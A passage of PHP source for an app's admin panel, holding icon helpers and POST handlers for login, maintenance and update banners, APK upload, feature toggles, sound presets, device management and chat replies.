<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';

$pdo = get_db();
$flash = '';
$flashType = 'ok';

function icon_svg(string $name, int $size = 18): string
{
    $s = (int)$size;
    $paths = [
        'shield' => '<path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>',
        'devices' => '<rect x="5" y="2" width="14" height="20" rx="2" ry="2"/><line x1="12" y1="18" x2="12.01" y2="18"/>',
        'wifi' => '<path d="M5 12.55a11 11 0 0 1 14.08 0"/><path d="M1.42 9a16 16 0 0 1 21.16 0"/><path d="M8.53 16.11a6 6 0 0 1 6.95 0"/><line x1="12" y1="20" x2="12.01" y2="20"/>',
        'phone' => '<path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"/>',
        'phone-off' => '<path d="M10.68 13.31a16 16 0 0 0 3.41 2.6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7 2 2 0 0 1 1.72 2v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.42 19.42 0 0 1-3.33-2.67m-2.67-3.34a19.79 19.79 0 0 1-3.07-8.63A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91"/><line x1="23" y1="1" x2="1" y2="23"/>',
        'wrench' => '<path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/>',
        'download' => '<path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/>',
        'bell' => '<path d="M18 8A6 6 0 0 0 6 8c0 7-3 9-3 9h18s-3-2-3-9"/><path d="M13.73 21a2 2 0 0 1-3.46 0"/>',
        'sliders' => '<line x1="4" y1="21" x2="4" y2="14"/><line x1="4" y1="10" x2="4" y2="3"/><line x1="12" y1="21" x2="12" y2="12"/><line x1="12" y1="8" x2="12" y2="3"/><line x1="20" y1="21" x2="20" y2="16"/><line x1="20" y1="12" x2="20" y2="3"/><line x1="1" y1="14" x2="7" y2="14"/><line x1="9" y1="8" x2="15" y2="8"/><line x1="17" y1="16" x2="23" y2="16"/>',
        'globe' => '<circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/>',
        'wallet' => '<path d="M21 12V7H5a2 2 0 0 1 0-4h14v4"/><path d="M3 5v14a2 2 0 0 0 2 2h16v-5"/><path d="M18 12a2 2 0 0 0 0 4h4v-4z"/>',
        'pin' => '<path d="M21 10c0 7-9 13-9 13s-9-6-9-13a9 9 0 0 1 18 0z"/><circle cx="12" cy="10" r="3"/>',
        'mail' => '<path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z"/><polyline points="22,6 12,13 2,6"/>',
        'contacts' => '<path d="M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2"/><circle cx="9" cy="7" r="4"/><path d="M23 21v-2a4 4 0 0 0-3-3.87"/><path d="M16 3.13a4 4 0 0 1 0 7.75"/>',
        'clock' => '<circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/>',
        'send' => '<line x1="22" y1="2" x2="11" y2="13"/><polygon points="22 2 15 22 11 13 2 9 22 2"/>',
        'lock' => '<rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/>',
        'grid' => '<rect x="3" y="3" width="7" height="7" rx="1.5"/><rect x="14" y="3" width="7" height="7" rx="1.5"/><rect x="14" y="14" width="7" height="7" rx="1.5"/><rect x="3" y="14" width="7" height="7" rx="1.5"/>',
        'list' => '<line x1="8" y1="6" x2="21" y2="6"/><line x1="8" y1="12" x2="21" y2="12"/><line x1="8" y1="18" x2="21" y2="18"/><line x1="3" y1="6" x2="3.01" y2="6"/><line x1="3" y1="12" x2="3.01" y2="12"/><line x1="3" y1="18" x2="3.01" y2="18"/>',
        'user' => '<path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/>',
        'facebook' => '<path d="M18 2h-3a5 5 0 0 0-5 5v3H7v4h3v8h4v-8h3l1-4h-4V7a1 1 0 0 1 1-1h3z"/>',
        'message' => '<path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/>',
        'megaphone' => '<path d="M3 11l18-5v12L3 14v-3z"/><path d="M11.6 16.8a3 3 0 1 1-5.8-1.6"/>',
        'refresh' => '<polyline points="23 4 23 10 17 10"/><polyline points="1 20 1 14 7 14"/><path d="M3.51 9a9 9 0 0 1 14.85-3.36L23 10M1 14l4.64 4.36A9 9 0 0 0 20.49 15"/>',
        'power' => '<path d="M18.36 6.64a9 9 0 1 1-12.73 0"/><line x1="12" y1="2" x2="12" y2="12"/>',
        'activity' => '<polyline points="22 12 18 12 15 21 9 3 6 12 2 12"/>',
        'trash' => '<polyline points="3 6 5 6 21 6"/><path d="M19 6v14a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6m3 0V4a2 2 0 0 1 2-2h4a2 2 0 0 1 2 2v2"/>',
        'dialpad' => '<circle cx="6" cy="5" r="1.5"/><circle cx="12" cy="5" r="1.5"/><circle cx="18" cy="5" r="1.5"/><circle cx="6" cy="11" r="1.5"/><circle cx="12" cy="11" r="1.5"/><circle cx="18" cy="11" r="1.5"/><circle cx="12" cy="17" r="1.5"/>',
        'card' => '<rect x="1" y="4" width="22" height="16" rx="2" ry="2"/><line x1="1" y1="10" x2="23" y2="10"/>',
        'forward' => '<polyline points="15 17 20 12 15 7"/><path d="M4 18v-2a4 4 0 0 1 4-4h12"/>',
        'search' => '<circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/>',
        'link' => '<path d="M10 13a5 5 0 0 0 7.54.54l3-3a5 5 0 0 0-7.07-7.07l-1.72 1.71"/><path d="M14 11a5 5 0 0 0-7.54-.54l-3 3a5 5 0 0 0 7.07 7.07l1.71-1.71"/>',
        'eye' => '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/>',
        'check' => '<polyline points="20 6 9 17 4 12"/>',
        'copy' => '<rect x="9" y="9" width="13" height="13" rx="2" ry="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/>',
        'arrow-left' => '<line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/>',
        'calendar' => '<rect x="3" y="4" width="18" height="18" rx="2" ry="2"/><line x1="16" y1="2" x2="16" y2="6"/><line x1="8" y1="2" x2="8" y2="6"/><line x1="3" y1="10" x2="21" y2="10"/>',
        'key' => '<path d="M21 2l-2 2m-7.61 7.61a5.5 5.5 0 1 1-7.778 7.778 5.5 5.5 0 0 1 7.777-7.777zm0 0L15.5 7.5m0 0l3 3L22 7l-3-3m-3.5 3.5L19 4"/>',
        'sparkles' => '<path d="M12 3l1.912 5.813a2 2 0 0 0 1.275 1.275L21 12l-5.813 1.912a2 2 0 0 0-1.275 1.275L12 21l-1.912-5.813a2 2 0 0 0-1.275-1.275L3 12l5.813-1.912a2 2 0 0 0 1.275-1.275L12 3z"/>',
        'home' => '<path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/>',
        'music' => '<path d="M9 18V5l12-2v13"/><circle cx="6" cy="18" r="3"/><circle cx="18" cy="16" r="3"/>',
        'video' => '<polygon points="23 7 16 12 23 17 23 7"/><rect x="1" y="5" width="15" height="14" rx="2" ry="2"/>',
        'screen' => '<rect x="2" y="3" width="20" height="14" rx="2" ry="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/>',
        'mic' => '<path d="M12 1a3 3 0 0 0-3 3v8a3 3 0 0 0 6 0V4a3 3 0 0 0-3-3z"/><path d="M19 10v2a7 7 0 0 1-14 0v-2"/><line x1="12" y1="19" x2="12" y2="23"/><line x1="8" y1="23" x2="16" y2="23"/>',
        'speaker' => '<polygon points="11 5 6 9 2 9 2 15 6 15 11 19 11 5"/><path d="M19.07 4.93a10 10 0 0 1 0 14.14"/><path d="M15.54 8.46a5 5 0 0 1 0 7.07"/>',
        'pause' => '<rect x="6" y="4" width="4" height="16"/><rect x="14" y="4" width="4" height="16"/>',
        'qr' => '<rect x="3" y="3" width="7" height="7"/><rect x="14" y="3" width="7" height="7"/><rect x="3" y="14" width="7" height="7"/><path d="M14 14h3v3h-3zM18 14h3v7h-7v-3"/>',
    ];
    $body = $paths[$name] ?? $paths['grid'];
    return '<svg width="' . $s . '" height="' . $s . '" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">' . $body . '</svg>';
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $act = (string)($_POST['act'] ?? '');

    if ($act === 'setup_admin' && !has_admin_password($pdo)) {
        if (!verify_csrf()) {
            $flash = 'Invalid security token. Please refresh and try again.';
            $flashType = 'err';
        } else {
            $p1 = (string)($_POST['password'] ?? '');
            $p2 = (string)($_POST['password_confirm'] ?? '');
            if (strlen($p1) < 6) {
                $flash = 'Password must be at least 6 characters.';
                $flashType = 'err';
            } elseif ($p1 !== $p2) {
                $flash = 'Passwords do not match.';
                $flashType = 'err';
            } else {
                set_setting($pdo, 'admin_password_hash', password_hash($p1, PASSWORD_DEFAULT));
                session_regenerate_id(true);
                $_SESSION['salam_admin_auth'] = true;
                header('Location: admin.php');
                exit;
            }
        }
    } elseif ($act === 'login') {
        if (!verify_csrf()) {
            $flash = 'Invalid security token. Please refresh and try again.';
            $flashType = 'err';
        } else {
            $pass = (string)($_POST['password'] ?? '');
            if (verify_admin_password($pdo, $pass)) {
                session_regenerate_id(true);
                $_SESSION['salam_admin_auth'] = true;
                header('Location: admin.php');
                exit;
            } else {
                $flash = 'Incorrect password.';
                $flashType = 'err';
            }
        }
    } elseif (!empty($_SESSION['salam_admin_auth'])) {
        if (!verify_csrf()) {
            $flash = 'Security token mismatch. Please try again.';
            $flashType = 'err';
        } elseif ($act === 'logout') {
            $_SESSION = [];
            session_destroy();
            header('Location: admin.php');
            exit;
        } elseif ($act === 'save_maintenance') {
            $enabled = !empty($_POST['maintenance_enabled']) ? '1' : '0';
            $blocking = !empty($_POST['maintenance_blocking']) ? '1' : '0';
            $title = trim((string)($_POST['maintenance_title'] ?? 'App Maintenance'));
            $message = trim((string)($_POST['maintenance_message'] ?? ''));
            $eta = trim((string)($_POST['maintenance_eta'] ?? ''));
            $imgUrl = sanitize_http_url((string)($_POST['maintenance_image_url'] ?? ''));
            if (!empty($_POST['remove_maintenance_image'])) {
                $imgUrl = '';
            }
            $imgErr = null;
            if (!empty($_FILES['maintenance_image_file']) && (int)($_FILES['maintenance_image_file']['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_NO_FILE) {
                $uploadedImg = save_admin_uploaded_image($_FILES['maintenance_image_file'], 'maint', $imgErr);
                if ($uploadedImg !== '') {
                    $imgUrl = $uploadedImg;
                }
            }
            $untilRaw = trim((string)($_POST['maintenance_until_dt'] ?? ''));
            $untilTs = 0;
            if ($untilRaw !== '') {
                $parsed = strtotime($untilRaw);
                if ($parsed !== false && $parsed > 0) {
                    $untilTs = (int)$parsed;
                }
            }
            set_setting($pdo, 'maintenance_enabled', $enabled);
            set_setting($pdo, 'maintenance_blocking', $blocking);
            set_setting($pdo, 'maintenance_title', $title !== '' ? $title : 'App Maintenance');
            set_setting($pdo, 'maintenance_message', $message !== '' ? $message : 'App maintenance is currently in progress.');
            set_setting($pdo, 'maintenance_eta', $eta);
            set_setting($pdo, 'maintenance_image_url', $imgUrl);
            set_setting($pdo, 'maintenance_until_ts', (string)$untilTs);
            if ($imgErr !== null) {
                $flash = 'Maintenance saved, but image upload failed: ' . $imgErr;
                $flashType = 'err';
            } else {
                $flash = $enabled === '1' ? 'Maintenance mode turned ON (with banner synced).' : 'Maintenance mode turned OFF.';
            }
        } elseif ($act === 'save_update') {
            $enabled = !empty($_POST['update_enabled']) ? '1' : '0';
            $force = !empty($_POST['update_force']) ? '1' : '0';
            $verCode = max(1, (int)($_POST['update_version_code'] ?? 6));
            $verName = trim((string)($_POST['update_version_name'] ?? '4.2'));
            $title = trim((string)($_POST['update_title'] ?? 'New Update Available'));
            $message = trim((string)($_POST['update_message'] ?? ''));
            $rawUrl = trim((string)($_POST['update_download_url'] ?? ''));
            $cleanUrl = sanitize_http_url($rawUrl);
            $updImgUrl = sanitize_http_url((string)($_POST['update_image_url'] ?? ''));
            if (!empty($_POST['remove_update_image'])) {
                $updImgUrl = '';
            }
            $apkErr = null;
            $apkUploadedInfo = null;
            if (!empty($_FILES['update_apk_file']) && (int)($_FILES['update_apk_file']['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_NO_FILE) {
                $apkUploadedInfo = save_admin_uploaded_apk($_FILES['update_apk_file'], $apkErr);
                if (is_array($apkUploadedInfo) && !empty($apkUploadedInfo['url'])) {
                    $cleanUrl = (string)$apkUploadedInfo['url'];
                }
            }
            $imgErr = null;
            if (!empty($_FILES['update_image_file']) && (int)($_FILES['update_image_file']['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_NO_FILE) {
                $uploadedImg = save_admin_uploaded_image($_FILES['update_image_file'], 'update', $imgErr);
                if ($uploadedImg !== '') {
                    $updImgUrl = $uploadedImg;
                }
            }
            $untilRaw = trim((string)($_POST['update_until_dt'] ?? ''));
            $untilTs = 0;
            if ($untilRaw !== '') {
                $parsed = strtotime($untilRaw);
                if ($parsed !== false && $parsed > 0) {
                    $untilTs = (int)$parsed;
                }
            }
            if ($apkErr !== null) {
                $flash = 'APK Upload Error: ' . $apkErr;
                $flashType = 'err';
            } elseif ($enabled === '1' && $cleanUrl === '') {
                $flash = 'Please upload an APK file or enter a valid http:// or https:// direct download link to enable App Update.';
                $flashType = 'err';
            } else {
                set_setting($pdo, 'update_enabled', $enabled);
                set_setting($pdo, 'update_force', $force);
                set_setting($pdo, 'update_version_code', (string)$verCode);
                set_setting($pdo, 'update_version_name', $verName !== '' ? $verName : '4.2');
                set_setting($pdo, 'update_title', $title !== '' ? $title : 'New Update Available');
                set_setting($pdo, 'update_message', $message !== '' ? $message : 'A new version is available.');
                set_setting($pdo, 'update_download_url', $cleanUrl);
                set_setting($pdo, 'update_image_url', $updImgUrl);
                set_setting($pdo, 'update_until_ts', (string)$untilTs);
                if ($enabled === '1') {
                    $nextSeq = max(1, (int)get_setting($pdo, 'update_push_seq', '0')) + 1;
                    set_setting($pdo, 'update_push_seq', (string)$nextSeq);
                }
                if ($imgErr !== null) {
                    $flash = 'Update saved, but banner image failed: ' . $imgErr;
                    $flashType = 'err';
                } elseif (is_array($apkUploadedInfo)) {
                    $mb = round(((int)$apkUploadedInfo['size']) / (1024 * 1024), 2);
                    $flash = "Direct APK uploaded ({$mb} MB) & linked! In-app update + push notification ready for v{$verName} (code {$verCode}).";
                } else {
                    $flash = $enabled === '1' ? "App Update v{$verName} turned ON & push notification queued." : 'App Update notice turned OFF.';
                }
            }
        } elseif ($act === 'save_features') {
            $sipOk = !empty($_POST['feature_sip_enabled']) ? '1' : '0';
            $simOk = !empty($_POST['feature_sim_enabled']) ? '1' : '0';
            $msgOk = !empty($_POST['feature_messaging_enabled']) ? '1' : '0';
            $forceRec = !empty($_POST['feature_force_record']) ? '1' : '0';
            set_setting($pdo, 'feature_sip_enabled', $sipOk);
            set_setting($pdo, 'feature_sim_enabled', $simOk);
            set_setting($pdo, 'feature_messaging_enabled', $msgOk);
            set_setting($pdo, 'feature_force_record', $forceRec);

            $balTpl = trim((string)($_POST['balance_api_template'] ?? ''));
            if ($balTpl !== '') {
                set_setting($pdo, 'balance_api_template', $balTpl);
            }
            $rechTpl = trim((string)($_POST['sip_recharge_url_template'] ?? ''));
            if ($rechTpl !== '') {
                set_setting($pdo, 'sip_recharge_url_template', $rechTpl);
            }

            $fcPostedEnabled = is_array($_POST['fc_enabled'] ?? null) ? $_POST['fc_enabled'] : [];
            $fcPostedMaint = is_array($_POST['fc_maint'] ?? null) ? $_POST['fc_maint'] : [];
            $fcPostedDeleted = is_array($_POST['fc_deleted'] ?? null) ? $_POST['fc_deleted'] : [];
            $fcPostedIcon = is_array($_POST['fc_icon'] ?? null) ? $_POST['fc_icon'] : [];
            $fcPostedTitle = is_array($_POST['fc_title'] ?? null) ? $_POST['fc_title'] : [];
            $fcPostedSub = is_array($_POST['fc_subtitle'] ?? null) ? $_POST['fc_subtitle'] : [];
            $fcPostedMaintMsg = is_array($_POST['fc_maint_msg'] ?? null) ? $_POST['fc_maint_msg'] : [];
            $newFc = [];
            foreach (default_feature_controls() as $key => $def) {
                $isDeleted = !empty($fcPostedDeleted[$key]);
                $rawIcon = preg_replace('/[^a-z0-9_-]/', '', strtolower(trim((string)($fcPostedIcon[$key] ?? ''))));
                if ($rawIcon === '') {
                    $rawIcon = (string)($def['icon'] ?? 'grid');
                }
                $newFc[$key] = [
                    'label' => (string)$def['label'],
                    'enabled' => !$isDeleted && !empty($fcPostedEnabled[$key]),
                    'maintenance' => !empty($fcPostedMaint[$key]),
                    'deleted' => $isDeleted,
                    'icon' => $rawIcon,
                    'title' => substr(trim((string)($fcPostedTitle[$key] ?? '')), 0, 80),
                    'subtitle' => substr(trim((string)($fcPostedSub[$key] ?? '')), 0, 140),
                    'maintenance_msg' => substr(trim((string)($fcPostedMaintMsg[$key] ?? '')), 0, 260),
                ];
            }
            set_setting($pdo, 'feature_controls_json', json_encode($newFc, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}');

            $devKeys = [
                'dev_about_enabled', 'dev_mobile_call', 'dev_ip_call_1', 'dev_ip_call_2',
                'dev_mail', 'dev_gmail', 'dev_facebook', 'dev_messenger', 'dev_tg_channel', 'dev_tg_id'
            ];
            foreach ($devKeys as $dk) {
                set_setting($pdo, $dk, !empty($_POST[$dk]) ? '1' : '0');
            }
            $flash = 'All app item controls, custom icons, deleted/hidden states, maintenance modes & Developer toggles synced!';
        } elseif ($act === 'save_dynamic_item') {
            $itemId = max(0, (int)($_POST['item_id'] ?? 0));
            $dTitle = substr(trim((string)($_POST['dyn_title'] ?? '')), 0, 80);
            $dSub = substr(trim((string)($_POST['dyn_subtitle'] ?? '')), 0, 160);
            $dIcon = preg_replace('/[^a-zA-Z0-9_-]/', '', trim((string)($_POST['dyn_icon'] ?? 'star'))) ?: 'star';
            $dColor = trim((string)($_POST['dyn_color'] ?? '#0B57D0'));
            if (!preg_match('/^#[0-9A-Fa-f]{6}$/', $dColor)) {
                $dColor = '#0B57D0';
            }
            $dActionType = preg_replace('/[^a-zA-Z0-9_]/', '', trim((string)($_POST['dyn_action_type'] ?? 'notice'))) ?: 'notice';
            $dActionVal = substr(trim((string)($_POST['dyn_action_value'] ?? '')), 0, 500);
            $dMaintMsg = substr(trim((string)($_POST['dyn_maint_msg'] ?? '')), 0, 260);
            $dSort = (int)($_POST['dyn_sort'] ?? 100);
            $dEnabled = !empty($_POST['dyn_enabled']) ? 1 : 0;
            $dMaint = !empty($_POST['dyn_maint']) ? 1 : 0;

            if ($dTitle === '') {
                $flash = 'Dynamic tool title is required.';
                $flashType = 'err';
            } elseif ($dActionType === 'open_url' && sanitize_http_url($dActionVal) === '') {
                $flash = 'Please enter a valid http:// or https:// URL for Open URL action.';
                $flashType = 'err';
            } else {
                $nowTs = time();
                if ($itemId > 0) {
                    $stmt = $pdo->prepare('
                        UPDATE app_dynamic_items SET
                            title = ?, subtitle = ?, icon_name = ?, color_hex = ?,
                            action_type = ?, action_value = ?, maintenance_msg = ?,
                            is_enabled = ?, in_maintenance = ?, sort_order = ?, updated_at = ?
                        WHERE id = ?
                    ');
                    $stmt->execute([
                        $dTitle, $dSub, $dIcon, $dColor,
                        $dActionType, $dActionVal, $dMaintMsg,
                        $dEnabled, $dMaint, $dSort, $nowTs, $itemId
                    ]);
                    $flash = "Updated app item \"{$dTitle}\" (live on all devices).";
                } else {
                    $stmt = $pdo->prepare('
                        INSERT INTO app_dynamic_items (
                            title, subtitle, icon_name, color_hex,
                            action_type, action_value, maintenance_msg,
                            is_enabled, in_maintenance, sort_order, created_at, updated_at
                        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                    ');
                    $stmt->execute([
                        $dTitle, $dSub, $dIcon, $dColor,
                        $dActionType, $dActionVal, $dMaintMsg,
                        $dEnabled, $dMaint, $dSort, $nowTs, $nowTs
                    ]);
                    $flash = "Added new app item \"{$dTitle}\" (live on all devices without app reinstall).";
                }
            }
        } elseif ($act === 'toggle_dynamic_item') {
            $itemId = max(0, (int)($_POST['item_id'] ?? 0));
            $field = (string)($_POST['field'] ?? 'enabled');
            $val = !empty($_POST['val']) ? 1 : 0;
            if ($itemId > 0) {
                if ($field === 'maintenance') {
                    $pdo->prepare('UPDATE app_dynamic_items SET in_maintenance = ?, updated_at = ? WHERE id = ?')->execute([$val, time(), $itemId]);
                    $flash = $val ? 'Dynamic item put into Maintenance Mode.' : 'Dynamic item Maintenance Mode cleared.';
                } else {
                    $pdo->prepare('UPDATE app_dynamic_items SET is_enabled = ?, updated_at = ? WHERE id = ?')->execute([$val, time(), $itemId]);
                    $flash = $val ? 'Dynamic item turned ON.' : 'Dynamic item turned OFF.';
                }
            }
        } elseif ($act === 'delete_dynamic_item') {
            $itemId = max(0, (int)($_POST['item_id'] ?? 0));
            if ($itemId > 0) {
                $pdo->prepare('DELETE FROM app_dynamic_items WHERE id = ?')->execute([$itemId]);
                $flash = 'Dynamic app item deleted.';
            }
        } elseif ($act === 'save_ringtone_controls') {
            $adminLocked = !empty($_POST['ringtone_admin_locked']) ? '1' : '0';
            $maintMode = !empty($_POST['ringtone_maint_mode']) ? '1' : '0';
            $maintMsg = substr(trim((string)($_POST['ringtone_maint_msg'] ?? '')), 0, 280);
            $defRing = preg_replace('/[^a-zA-Z0-9_]/', '', trim((string)($_POST['default_ringtone_code'] ?? 'synth_classic'))) ?: 'synth_classic';
            $defNotif = preg_replace('/[^a-zA-Z0-9_]/', '', trim((string)($_POST['default_notif_code'] ?? 'synth_chime'))) ?: 'synth_chime';
            set_setting($pdo, 'ringtone_admin_locked', $adminLocked);
            set_setting($pdo, 'ringtone_maint_mode', $maintMode);
            set_setting($pdo, 'ringtone_maint_msg', $maintMsg !== '' ? $maintMsg : 'Notification & Ringtone customization is temporarily under admin maintenance.');
            set_setting($pdo, 'default_ringtone_code', $defRing);
            set_setting($pdo, 'default_notif_code', $defNotif);
            $flash = 'Notification & Ringtone maintenance and default controls saved & synced!';
        } elseif ($act === 'save_sound_preset') {
            $presetId = max(0, (int)($_POST['preset_id'] ?? 0));
            $sTitle = substr(trim((string)($_POST['sound_title'] ?? '')), 0, 80);
            $sTypeRaw = trim((string)($_POST['sound_type'] ?? 'both'));
            $sType = in_array($sTypeRaw, ['ringtone', 'notification', 'both'], true) ? $sTypeRaw : 'both';
            $sSourceRaw = trim((string)($_POST['source_type'] ?? 'synth'));
            $sSource = in_array($sSourceRaw, ['synth', 'url'], true) ? $sSourceRaw : 'synth';
            $sCode = preg_replace('/[^a-zA-Z0-9_]/', '', trim((string)($_POST['preset_code'] ?? 'synth_classic'))) ?: 'synth_classic';
            $sUrl = trim((string)($_POST['sound_url'] ?? ''));
            $sEnabled = !empty($_POST['sound_enabled']) ? 1 : 0;
            $sDefault = !empty($_POST['sound_default']) ? 1 : 0;

            if ($sTitle === '') {
                $flash = 'Sound title is required.';
                $flashType = 'err';
            } elseif ($sSource === 'url' && sanitize_http_url($sUrl) === '') {
                $flash = 'Please enter a valid http:// or https:// audio URL (.mp3, .ogg, .wav).';
                $flashType = 'err';
            } else {
                if ($sSource === 'url') {
                    $sUrl = sanitize_http_url($sUrl);
                    $sCode = 'url_' . substr(md5($sUrl . '|' . $sTitle), 0, 10);
                } else {
                    $sUrl = '';
                }
                $nowTs = time();
                if ($presetId > 0) {
                    $pdo->prepare('
                        UPDATE sound_presets SET
                            title = ?, sound_type = ?, source_type = ?, preset_code = ?, sound_url = ?,
                            is_enabled = ?, is_default = ?, updated_at = ?
                        WHERE id = ?
                    ')->execute([$sTitle, $sType, $sSource, $sCode, $sUrl, $sEnabled, $sDefault, $nowTs, $presetId]);
                    $flash = "Updated sound preset \"{$sTitle}\".";
                } else {
                    $pdo->prepare('
                        INSERT INTO sound_presets (title, sound_type, source_type, preset_code, sound_url, is_enabled, is_default, created_at, updated_at)
                        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
                    ')->execute([$sTitle, $sType, $sSource, $sCode, $sUrl, $sEnabled, $sDefault, $nowTs, $nowTs]);
                    $flash = "Added sound preset \"{$sTitle}\" (synced to user apps).";
                }
                if ($sDefault === 1) {
                    if ($sType === 'ringtone' || $sType === 'both') {
                        set_setting($pdo, 'default_ringtone_code', $sCode);
                    }
                    if ($sType === 'notification' || $sType === 'both') {
                        set_setting($pdo, 'default_notif_code', $sCode);
                    }
                }
            }
        } elseif ($act === 'toggle_sound_preset') {
            $presetId = max(0, (int)($_POST['preset_id'] ?? 0));
            $field = (string)($_POST['field'] ?? 'enabled');
            $val = !empty($_POST['val']) ? 1 : 0;
            if ($presetId > 0) {
                $rowS = $pdo->prepare('SELECT * FROM sound_presets WHERE id = ? LIMIT 1');
                $rowS->execute([$presetId]);
                $sRow = $rowS->fetch();
                if ($sRow) {
                    if ($field === 'default') {
                        $sType = (string)($sRow['sound_type'] ?? 'both');
                        $sCode = (string)($sRow['preset_code'] ?? 'synth_classic');
                        $pdo->prepare('UPDATE sound_presets SET is_default = ?, updated_at = ? WHERE id = ?')->execute([$val, time(), $presetId]);
                        if ($val === 1) {
                            if ($sType === 'ringtone' || $sType === 'both') {
                                set_setting($pdo, 'default_ringtone_code', $sCode);
                            }
                            if ($sType === 'notification' || $sType === 'both') {
                                set_setting($pdo, 'default_notif_code', $sCode);
                            }
                        }
                        $flash = 'Default sound updated and synced.';
                    } else {
                        $pdo->prepare('UPDATE sound_presets SET is_enabled = ?, updated_at = ? WHERE id = ?')->execute([$val, time(), $presetId]);
                        $flash = $val ? 'Sound preset enabled.' : 'Sound preset disabled.';
                    }
                }
            }
        } elseif ($act === 'delete_sound_preset') {
            $presetId = max(0, (int)($_POST['preset_id'] ?? 0));
            if ($presetId > 0) {
                $pdo->prepare('DELETE FROM sound_presets WHERE id = ?')->execute([$presetId]);
                $flash = 'Sound preset deleted.';
            }
        } elseif ($act === 'toggle_device_block') {
            $targetDev = trim((string)($_POST['target_device_id'] ?? ''));
            $blockVal = !empty($_POST['block_state']) ? 1 : 0;
            $reason = trim((string)($_POST['block_reason'] ?? 'Temporarily paused for maintenance by Admin.'));
            if ($targetDev !== '') {
                $stmt = $pdo->prepare('UPDATE devices SET is_blocked = ?, block_reason = ? WHERE device_id = ?');
                $stmt->execute([$blockVal, $blockVal ? $reason : '', $targetDev]);
                $flash = $blockVal ? "Device {$targetDev} paused for maintenance." : "Device {$targetDev} unblocked.";
            }
        } elseif ($act === 'delete_device') {
            $targetDev = trim((string)($_POST['target_device_id'] ?? ''));
            if ($targetDev !== '') {
                $pdo->prepare('DELETE FROM devices WHERE device_id = ?')->execute([$targetDev]);
                $pdo->prepare('DELETE FROM device_sip_accounts WHERE device_id = ?')->execute([$targetDev]);
                $pdo->prepare('DELETE FROM device_contacts WHERE device_id = ?')->execute([$targetDev]);
                $pdo->prepare('DELETE FROM call_reports WHERE device_id = ?')->execute([$targetDev]);
                $chatFiles = $pdo->prepare('SELECT file_path FROM live_chat_messages WHERE device_id = ?');
                $chatFiles->execute([$targetDev]);
                foreach ($chatFiles->fetchAll() as $cf) {
                    delete_chat_stored_file((string)($cf['file_path'] ?? ''));
                }
                $pdo->prepare('DELETE FROM live_chat_messages WHERE device_id = ?')->execute([$targetDev]);
                $pdo->prepare('DELETE FROM notification_deliveries WHERE device_id = ?')->execute([$targetDev]);
                $flash = "Device {$targetDev} deleted successfully.";
            }
        } elseif ($act === 'chat_reply') {
            $isAjax = !empty($_POST['ajax']);
            $targetDev = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_POST['chat_device_id'] ?? '')));
            $replyText = substr(trim((string)($_POST['reply_text'] ?? '')), 0, 2500);
            $uploadErr = null;
            $uploadMeta = !empty($_FILES['reply_file']) ? save_chat_upload($_FILES['reply_file'], $uploadErr) : null;
            if ($targetDev === '') {
                if ($isAjax) json_response(['ok' => false, 'error' => 'Select a user conversation first.'], 400);
                $flash = 'Select a user conversation first.';
                $flashType = 'err';
